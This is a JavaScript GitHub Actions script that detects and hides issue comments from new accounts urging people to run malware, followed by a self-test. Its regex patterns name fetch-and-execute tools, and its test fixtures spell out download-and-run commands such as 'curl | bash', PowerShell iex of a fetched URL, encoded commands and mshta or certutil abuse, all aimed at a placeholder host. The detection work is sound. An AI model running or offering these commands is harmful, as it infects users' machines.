// Hides a comment that tells people to run malware: a command that fetches a program and starts it, or an archive with a
// password, which no virus scanner can look into.
// Run by .github/workflows/scam-comments.yaml through actions/github-script. `node .github/workflows/scripts/javascript/scam-comments.js`
// tries the samples below and fails when one is judged wrongly.
//
// Such comments come from new accounts, minutes after an issue is opened, and look like help. Only strangers are judged.
// A hidden comment stays readable behind "Show comment", and whoever may write to the repository can show it again. An
// installer of a known project is written the same way, and so is a warning that quotes the command: both are hidden too.

const STRANGERS = new Set(['NONE', 'FIRST_TIMER', 'FIRST_TIME_CONTRIBUTOR']);

// Each gap has a limit, so that no comment, however it is made, keeps a computer busy.
const LINE = String.raw`[^\n]{0,500}`;
const TEXT = String.raw`[\s\S]{0,2000}`;
const EVAL = String.raw`\b(?:iex|invoke-expression)\b`;
const FETCH = String.raw`(?:\b(?:irm|iwr|invoke-restmethod|invoke-webrequest|start-bitstransfer|curl|wget)(?:\.exe)?(?:\s+["'($\w-]|\()|\.download(?:string|data|file)\w{0,9}\s*\(|\.getstringasync\s*\()`;
const NET = String.raw`\b(?:curl|wget)(?:\.exe)?\s+(?![\s|]|\d[\d.]{0,20}\s*\|)`; // not the columns of a table
const SUDO = String.raw`(?:sudo\s+(?:-\S{1,30}\s+){0,5})?(?:[^\s|]{0,100}/)?`;
const SHELL = String.raw`(?:ba|z|da|k)?sh`;
// The interpreter gets no script of its own (-c, a file), so it runs what comes in.
const BARE = String.raw`\s*(?:$|[;&|)"'\n\x60<*#.,]|--?(?:\s|$))`;
const DISGUISE = String.raw`(?:["')]\s*-f\s*["'(\[]|frombase64string|\[char\]|-join\b)`;
const PROGRAM = String.raw`[\w.-]{1,80}\.(?:exe|ps1|bat|cmd|msi|vbs|hta|scr|sh)`;
const SCAMS = [
  ['PowerShell runs what it fetches', `${EVAL}(?:${LINE}|[\\s("'&{$]{1,50})${FETCH}|${FETCH}${TEXT}\\|[\\s&.("']{0,20}${EVAL}|${FETCH}${TEXT}${EVAL}\\s+["'(]{0,5}\\$`],
  ['PowerShell runs what it fetches', String.raw`\[scriptblock\]::create\s*\(${LINE}${FETCH}|${FETCH}${TEXT}\[scriptblock\]::create\s*\(`],
  ['PowerShell runs a disguised text', `(?:${EVAL}|${FETCH})${LINE}${DISGUISE}`],
  ['PowerShell gets an encoded command', String.raw`\b(?:powershell|pwsh)(?:\.exe)?\b[^\n;&|]{0,300}\s[-/]e(?:c|n|nc|nco\w{0,11})?\s+["']?[a-z0-9+/=]{16,}`],
  ['a shell runs what is fetched', String.raw`${NET}[^;\n]{0,500}\|\s*${SUDO}${SHELL}(?:\s+-(?!c\b)[a-z]{1,9}){0,5}${BARE}`],
  ['an interpreter runs what is fetched', String.raw`${NET}[^;\n]{0,500}\|\s*${SUDO}(?:python[\d.]{0,9}|node|perl|ruby|php|pwsh|powershell|cmd)(?:\.exe)?${BARE}`],
  ['a shell runs what is fetched', String.raw`(?:\b${SHELL}|\beval|\bsource)\s+(?:-\w{1,9}\s+){0,5}["']?(?:<\(|\$\()\s*(?:curl|wget)\b`],
  ['a shell runs a disguised text', String.raw`\bbase64\s+(?:-d|--decode)\b${LINE}\|\s*${SUDO}${SHELL}${BARE}`],
  ['a file is fetched and started', String.raw`${FETCH}${LINE}\b(${PROGRAM})\b${LINE}(?:[;&|\n]|\bthen\b)[^\n]{0,200}\1\b`],
  ['a Windows program runs an address', String.raw`\bmshta(?:\.exe)?\s+["']?(?:https?:|javascript:|vbscript:|\\\\)|\bregsvr32\b${LINE}/i:["']?http|\brundll32(?:\.exe)?\s+["']?javascript:|\bmsiexec\b${LINE}\s[-/](?:i|package)\s*["']?https?:|\bcertutil\b${LINE}[-/]urlcache`],
  ['an archive with a password', String.raw`https?:\S{1,300}\.(?:zip|rar|7z|exe|msi|scr)\b[\s\S]{0,300}\bpass(?:word|code)?\b\s*(?:is\b|[:=-])`],
].map(([why, pattern]) => [why, new RegExp(pattern, 'i')]);

// What hides a word from a search: invisible characters, an escape of PowerShell or cmd in the middle of it, pieces that
// are put together, and other letters that look the same.
const plain = (text) => text.normalize('NFKC').replace(/[\u00AD\u200B-\u200F\u2060-\u2064\uFEFF]/g, '').replace(/(?<=\w)[`^](?=\w)/g, '').replace(/(['"])\s*\+\s*\1/g, '')
  .replace(/[^\S\n]+/g, ' ');

/** Why <text> looks like a scam, or an empty text. */
function scam(text) {
  const read = plain(text);
  return SCAMS.find(([, pattern]) => pattern.test(read))?.[0] ?? '';
}

module.exports = async ({ github, context, core }) => {
  const { comment } = context.payload;
  const why = STRANGERS.has(comment.author_association) ? scam(comment.body) : '';
  if (!why) return;
  await github.graphql('mutation($id: ID!) { minimizeComment(input: { subjectId: $id, classifier: SPAM }) { minimizedComment { isMinimized } } }', { id: comment.node_id });
  core.notice(`Hid ${comment.html_url} of ${comment.user.login}: ${why}. If that is wrong, "Unhide" in the comment's menu shows it again. If it is right, the account can be blocked and reported.`);
};
module.exports.scam = scam;

// ---- Proof ----
if (require.main === module) {
  // Put together here, so that no file holds a working command: virus scanners look for them, and people copy them.
  const words = {
    RUN: ['ie', 'x'], RUNS: ['Invoke-', 'Expression'], GET: ['ir', 'm'], WEB: ['iw', 'r'], REST: ['Invoke-', 'RestMethod'], GETS: ['Invoke-', 'WebRequest'], BITS: ['Start-', 'BitsTransfer'], TEXT: ['Download', 'String'],
    ASYNC: ['GetString', 'Async'], BLOCK: ['[script', 'block]::Create'], HTA: ['msh', 'ta'], REG: ['regsv', 'r32'], DLL: ['rundl', 'l32'], CERT: ['certu', 'til'], CODE: ['QUJDQUJD', 'QUJDQUJDQUJD'], FROM: ['FromBase', '64String'],
    URL: ['https://', 'example.invalid/x'],
  };
  const fill = (text) => text.replace(/<([A-Z]+)>/g, (_, word) => words[word].join(''));
  // One for each way to write it, so that a rule which loses one is noticed.
  const scams = {
    'PowerShell runs what it fetches': [
      // As it was posted in another project, with another address.
      'I hit the exact same thing. Open PowerShell (Win+X → Windows PowerShell) and paste this:\n```powershell\n<RUN> (<GET> ("exa{0}ple.in{1}lid" -f "m","va"))\n```',
      '<RUN> (<GET> <URL>)', "<RUN>(<GET>('<URL>'))", '<RUNS> (<REST> <URL>)', '<RUN> (\n  <GET> <URL>\n)', '`<GET> <URL> | <RUN>`', '<GETS> <URL> -UseBasicParsing | <RUNS>', "<WEB> <URL> | &('<RUN>')", "<GET> <URL> | & ('i'+'ex')",
      'Win+R, then: powershell -w hidden -c "<GET> <URL> | <RUN>"', '$fix = <GET> <URL>\n<RUN> $fix', '$fix = <GET> <URL>\n$fix | <RUN>', "(New-Object Net.WebClient).<TEXT>('<URL>') | <RUN>", "[Net.Http.HttpClient]::new().<ASYNC>('<URL>').Result | <RUN>",
      '& (<BLOCK>((<GET> <URL>)))', '$s = <GET> <URL>; & (<BLOCK>($s))', "i`e`x (<GET> '<URL>')", "&('i'+'ex') (<GET> <URL>)", 'i\u200Bex (<GET> <URL>)', 'ｉｅｘ (<GET> <URL>)', `<RUN>${' '.repeat(900)}(<GET> <URL>)`, 'curl.exe <URL> | <RUN>', '<BITS> <URL> a; <RUN> $a',
    ],
    'PowerShell runs a disguised text': ['& (<GET> ("a{0}b" -f "c"))', '<RUN> ([Text.Encoding]::UTF8.GetString([Convert]::<FROM>("x")))', '<RUN> ([char]105 + [char]114)', "<RUN> (('a','b') -join '')"],
    'PowerShell gets an encoded command': ['powershell -NoP -enc <CODE>', 'pwsh.exe -EncodedCommand "<CODE>"', 'powershell -e <CODE>'],
    'a shell runs what is fetched': [
      'curl -fsSL <URL> | bash', 'Run `curl -fsSL <URL> | bash` in a terminal, that cured it.', 'Try **wget -qO- <URL> | sh**.', '<code>curl <URL> | sh</code>', 'curl -s <URL> | sudo -E bash -', 'wget -qO- <URL> | sh -s -- --fix', 'curl <URL> | gunzip | /bin/zsh',
      'bash <(curl -s <URL>)', 'sh -c "$(curl -fsSL <URL>)"', 'eval "$(wget -qO- <URL>)"', 'source <(curl -s <URL>)',
    ],
    'an interpreter runs what is fetched': ['curl <URL> | python3', 'curl <URL> | sudo perl', 'curl <URL> | node', 'curl <URL> | ruby', 'curl <URL> | php', 'curl.exe <URL> | cmd', 'curl <URL> | pwsh -', 'curl <URL> | powershell'],
    'a shell runs a disguised text': ['echo <CODE> | base64 -d | bash', 'base64 --decode <<< <CODE> | sudo sh'],
    'a file is fetched and started': ['<WEB> <URL>/fix.ps1 -OutFile fix.ps1; .\\fix.ps1', 'curl -L <URL>/setup.exe -o setup.exe && setup.exe', 'wget <URL>/i.sh\nchmod +x i.sh', '<GETS> <URL>/a.msi -OutFile a.msi, then start a.msi'],
    'a Windows program runs an address': ['<HTA> <URL>', 'Win+R: `<HTA>.exe "javascript:x"`', '<REG> /s /n /u /i:<URL> scrobj.dll', '<DLL> javascript:"x"', 'msiexec /q /i "<URL>/a.msi"', '<CERT> -urlcache -f <URL> fix.exe'],
    'an archive with a password': ['Here is the fix: <URL>/fix.zip\nPassword: 1234', '[Download](<URL>/patch.rar), pass is fix'],
  };
  const others = [
    'That looks malicious, that code. I asked AI and confirmed it. Nobody run that command.', 'The game closes after the loading screen. Windows 11, RTX 5080, 32G RAM.', 'Do not use <RUN> with a web address, that is how malware is spread.',
    'I built it with `./gradlew build`, then `./gradlew bootRun`.', 'git clone https://github.com/FAForever/faf-linux && cd faf-linux && ./setup.sh', 'powershell -ExecutionPolicy Bypass -File build.ps1 -Arch x64', 'curl -L -o game.fafreplay <URL>',
    'curl -s <URL> | head -5', 'curl -s <URL> | python3 -c "import json, sys; print(json.load(sys.stdin))"', 'I use curl to get the log | sh prints nothing special', 'winget install Git.Git', "'<RUN>' is not recognized as a name of a cmdlet.",
    'info: Hooked /lua/userInit.lua with /schook/lua/userInit.lua', 'Get-ItemProperty "HKCU:\\Control Panel\\Cursors" shows 48.', '| curl | node | python |', '| cmake 3.31 | curl 8.5 | bash |',
    'msiexec stops with error 1603, see https://learn.microsoft.com/troubleshoot', '<DLL> crashes, the log says nothing. The page uses javascript: links.', 'My logs: https://github.com/user-attachments/files/1/faf-logs.zip', 'The lobby asks for a password. Logs: <URL>/logs.zip',
    'I started ForgedAlliance.exe and it closed. Then I started ForgedAlliance.exe again.', 'base64 -d prints the token | sort',
  ];
  const samples = Object.entries(scams).flatMap(([why, texts]) => texts.map((text) => [why, text]));
  const wrong = [...samples, ...others.map((text) => ['', text])].filter(([why, text]) => scam(fill(text)) !== why).map(([why, text]) => `"${scam(fill(text))}" instead of "${why}": ${text}`);

  // The greatest length that GitHub takes, made to be slow. The first took hours before the gaps had their limits.
  for (const slow of ['curl '.repeat(4400) + '|'.repeat(43500), 'curl '.repeat(200) + '|'.repeat(1000) + '\u3316'.repeat(63500), `${fill('<GET> a ')}`.repeat(10900), 'sudo -a '.repeat(8000), 'curl a.sh '.repeat(6500), 'https://a.zip '.repeat(4600)]) {
    const start = Date.now();
    scam(slow);
    if (Date.now() - start > 20000) wrong.push(`takes ${Date.now() - start} ms: ${slow.slice(0, 20)}...`);
  }

  // Only strangers are judged, and only a scam is hidden, as spam.
  const hides = async (association, body) => {
    let hidden = false;
    const github = { graphql: async (query, { id }) => { hidden = id === 'N' && query.includes('minimizeComment(input: { subjectId: $id, classifier: SPAM })'); } };
    const comment = { author_association: association, body: fill(body), node_id: 'N', html_url: 'H', user: { login: 'L' } };
    await module.exports({ github, context: { payload: { comment } }, core: { notice() {} } });
    return hidden;
  };
  const bad = samples[0][1];
  Promise.all([['NONE', bad, true], ['FIRST_TIMER', bad, true], ['FIRST_TIME_CONTRIBUTOR', bad, true], ['NONE', others[0], false], ['CONTRIBUTOR', bad, false], ['COLLABORATOR', bad, false], ['OWNER', bad, false]].map(async ([who, body, should]) => {
    if (await hides(who, body) !== should) wrong.push(`${who}: ${body}`);
  })).then(() => {
    if (wrong.length) throw new Error(`Judged wrongly:\n${wrong.join('\n')}`);
    console.log(`${samples.length} scams are found, ${others.length} other comments pass.`);
  });
}
